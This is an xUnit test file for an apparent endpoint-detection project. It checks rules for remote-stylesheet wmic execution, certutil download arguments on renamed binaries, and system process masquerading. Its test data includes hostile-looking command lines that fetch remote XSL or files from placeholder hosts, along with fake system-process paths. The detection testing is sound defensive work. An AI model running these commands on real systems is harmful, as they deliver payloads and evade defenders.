using System.Text.Json;
using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Replay;
using Xunit;

namespace BruceEDR.Tests;

/// <summary>
/// The three rules the Mastery incidents needed because no shipped rule honestly covered their technique: a remote
/// style sheet loaded by wmic.exe, certutil's download arguments on a program with another name, and a Windows system
/// process name in the wrong place or under the wrong parent. Each is shown to fire on the behaviour and to stay quiet on
/// the genuine thing beside it. In the replay-alone collection because a rule's regex has a 25 ms budget.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class MasteryRuleTests
{
    private const string Wmic = "wmic-remote-xsl-script";
    private const string Renamed = "certutil-arguments-on-a-renamed-program";
    private const string Masquerade = "system-process-name-masquerade";

    private static string Start(int at, int pid, int parent, string name, string image, string cmd)
        => JsonSerializer.Serialize(new { at, kind = "ProcessStart", pid, parentPid = parent, processName = name, imagePath = image, commandLine = cmd });

    private static TeachingFixtures.Replayed Run(params string[] events)
    {
        var lines = new List<string> { """{"meta":{"name":"rule-probe","start":"2026-01-01T00:00:00Z","expect":[]}}""" };
        lines.AddRange(events);
        var scenario = TraceFormat.Parse(lines, "rule-probe", out var warnings);
        Assert.Empty(warnings);
        return TeachingFixtures.Replay(scenario, TeachingFixtures.ShippedRules());
    }

    private static bool Fired(TeachingFixtures.Replayed r, int pid, string rule)
        => r.Engine.SnapshotOne(pid)!.ReasonLog.Any(x => x.RuleId == rule);

    private static string Explorer(int at = 0) => Start(at, 100, 4, "explorer.exe", @"C:\Windows\explorer.exe", @"C:\Windows\explorer.exe");

    [Fact]
    public void The_three_rules_ship_in_the_core_pack_with_techniques_and_honest_false_positives()
    {
        var rules = TeachingFixtures.ShippedRules().Rules;
        foreach (var id in new[] { Wmic, Renamed, Masquerade })
        {
            var r = rules.Single(x => x.Id == id);
            Assert.True(r.Score is >= 40 and < 70, id + " must warn on its own and need company to contain");
            Assert.NotEmpty(r.Techniques);
            Assert.NotEmpty(r.FalsePositives);
            Assert.True(AttackCatalog.IsKnown(r.Techniques[0]), id + ": " + r.Techniques[0] + " is not in the ATT&CK table");
        }
        // They are appended: the rules that came before keep their place in the pack.
        var ids = rules.Select(x => x.Id).ToList();
        Assert.True(ids.IndexOf(Wmic) > ids.IndexOf("recovery-boot-repair-disabled"));
        Assert.True(ids.IndexOf(Renamed) > ids.IndexOf(Wmic));
        Assert.True(ids.IndexOf(Masquerade) > ids.IndexOf(Renamed));
    }

    [Theory]
    [InlineData(@"wmic.exe os get /format:""http://198.51.100.60/ms/update.xsl""")]
    [InlineData(@"wmic process list /FORMAT:'https://198.51.100.60/x.xsl'")]
    [InlineData(@"wmic os get /format: ""\\192.0.2.15\share\x.xsl""")]
    public void A_wmic_that_loads_a_style_sheet_from_the_network_warns(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "wmic.exe", @"C:\Windows\System32\wbem\WMIC.exe", command));
        Assert.True(Fired(r, 200, Wmic));
        Assert.Contains(r.Verdicts, v => v.Snapshot.Pid == 200 && v.Verdict == Verdict.Warn);
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Theory]
    [InlineData(@"wmic.exe os get caption /format:list")]
    [InlineData(@"wmic.exe process get name,processid /format:csv")]
    [InlineData(@"wmic.exe process list /format:texttable.xsl")]
    [InlineData(@"wmic.exe product get name /format:""htable.xsl""")]
    [InlineData(@"wmic.exe qfe list brief /format:table")]
    public void Ordinary_wmic_formats_do_not(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "wmic.exe", @"C:\Windows\System32\wbem\WMIC.exe", command));
        Assert.False(Fired(r, 200, Wmic));
    }

    [Fact]
    public void A_style_sheet_address_on_a_program_that_is_not_wmic_is_not_this_rule()
    {
        var r = Run(Explorer(), Start(1000, 200, 100, "tool.exe", @"C:\Tools\tool.exe", @"tool.exe /format:""http://198.51.100.60/x.xsl"""));
        Assert.False(Fired(r, 200, Wmic));
    }

    [Theory]
    [InlineData(@"igfxsvc.exe -urlcache -split -f http://198.51.100.70/a.dat C:\ProgramData\a.dat")]
    [InlineData(@"""C:\ProgramData\Intel\igfxsvc.exe"" -urlcache -f https://198.51.100.70/a.dat a.dat")]
    [InlineData(@"updater.exe -verifyctl -f -split ftp://198.51.100.70/a.crt")]
    public void Certutil_download_arguments_on_another_name_warn(string command)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, Path.GetFileName(command.Split(' ')[0].Trim('"')), @"C:\ProgramData\Intel\igfxsvc.exe", command));
        Assert.True(Fired(r, 200, Renamed));
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void The_real_certutil_is_the_other_rules_and_certutil_without_an_address_scores_nothing()
    {
        var real = Run(Explorer(), Start(1000, 200, 100, "certutil.exe", @"C:\Windows\System32\certutil.exe", @"certutil.exe -urlcache -split -f http://198.51.100.70/a.dat a.dat"));
        Assert.True(Fired(real, 200, "certutil-remote-download"));
        Assert.False(Fired(real, 200, Renamed));

        var store = Run(Explorer(), Start(1000, 200, 100, "certutil.exe", @"C:\Windows\System32\certutil.exe", @"certutil.exe -store -user My"));
        Assert.False(Fired(store, 200, Renamed));
        Assert.Equal(0, store.Engine.SnapshotOne(200)!.Score);

        var noAddress = Run(Explorer(), Start(1000, 200, 100, "igfxsvc.exe", @"C:\ProgramData\Intel\igfxsvc.exe", @"igfxsvc.exe -urlcache"));
        Assert.False(Fired(noAddress, 200, Renamed));
        var curl = Run(Explorer(), Start(1000, 200, 100, "curl.exe", @"C:\Windows\System32\curl.exe", @"curl.exe -L -o a.dat https://198.51.100.70/a.dat"));
        Assert.False(Fired(curl, 200, Renamed));
    }

    [Theory]
    [InlineData("svchost.exe", @"C:\ProgramData\Intel\Telemetry\svchost.exe", "svchost.exe -k netsvcs", "wrong folder")]
    [InlineData("taskhostw.exe", @"C:\Users\Public\Windows\System32\taskhostw.exe", "taskhostw.exe", "a folder whose tail looks like the system folder")]
    [InlineData("lsass.exe", @"C:\Windows\Temp\lsass.exe", "lsass.exe", "wrong folder")]
    [InlineData("RuntimeBroker.exe", @"C:\Users\student\AppData\Local\Temp\RuntimeBroker.exe", "RuntimeBroker.exe -Embedding", "wrong folder")]
    public void A_system_process_name_outside_the_system_folder_warns(string name, string image, string command, string why)
    {
        var r = Run(Explorer(), Start(1000, 200, 100, name, image, command));
        Assert.True(Fired(r, 200, Masquerade), why);
        Assert.DoesNotContain(r.Verdicts, v => v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void The_right_file_with_the_wrong_parent_warns_and_the_right_parent_does_not()
    {
        string svchost = @"C:\Windows\System32\svchost.exe";
        // svchost.exe under services.exe is how Windows runs it; under cmd.exe, or under another svchost.exe, it is not.
        var r = Run(
            Start(0, 10, 4, "wininit.exe", @"C:\Windows\System32\wininit.exe", "wininit.exe"),
            Start(0, 20, 10, "services.exe", @"C:\Windows\System32\services.exe", @"C:\Windows\system32\services.exe"),
            Start(0, 21, 10, "lsass.exe", @"C:\Windows\System32\lsass.exe", @"C:\Windows\system32\lsass.exe"),
            Start(100, 30, 20, "svchost.exe", svchost, "svchost.exe -k netsvcs -p -s Schedule"),
            Start(200, 40, 30, "taskhostw.exe", @"C:\Windows\System32\taskhostw.exe", "taskhostw.exe"),
            Explorer(300),
            Start(400, 50, 100, "cmd.exe", @"C:\Windows\System32\cmd.exe", "cmd.exe"),
            Start(500, 60, 50, "svchost.exe", svchost, "svchost.exe -k netsvcs -p"),
            Start(600, 70, 100, "lsass.exe", @"C:\Windows\System32\lsass.exe", "lsass.exe"),
            Start(700, 80, 100, "services.exe", @"C:\Windows\System32\services.exe", "services.exe"));

        foreach (int genuine in new[] { 20, 21, 30, 40 })
            Assert.False(Fired(r, genuine, Masquerade), "pid " + genuine);
        foreach (int wrongParent in new[] { 60, 70, 80 })
            Assert.True(Fired(r, wrongParent, Masquerade), "pid " + wrongParent);
    }

    [Theory]
    [InlineData(@"C:\Windows\SysWOW64\dllhost.exe")]
    [InlineData(@"D:\Windows\System32\svchost.exe")]
    [InlineData(@"C:\Windows\WinSxS\amd64_microsoft-windows-services-svchost_31bf3856ad364e35_10.0.22621.1_none_0000000000000000\svchost.exe")]
    public void System_files_in_the_places_windows_keeps_them_do_not_warn(string image)
    {
        string name = Path.GetFileName(image);
        var r = Run(
            Start(0, 20, 4, "services.exe", @"C:\Windows\System32\services.exe", "services.exe"),
            Start(100, 200, 20, name, image, name));
        Assert.False(Fired(r, 200, Masquerade));
    }

    [Fact]
    public void A_name_that_only_looks_like_a_system_process_is_not_in_the_list_and_an_unknown_parent_is_not_a_wrong_one()
    {
        var other = Run(Explorer(), Start(1000, 200, 100, "svchosts.exe", @"C:\Tools\svchosts.exe", "svchosts.exe"));
        Assert.False(Fired(other, 200, Masquerade));
        // The parent was never seen start, so there is nothing to compare: the rule does not guess.
        var unknown = Run(Start(1000, 200, 999, "svchost.exe", @"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs -p"));
        Assert.False(Fired(unknown, 200, Masquerade));
    }
}
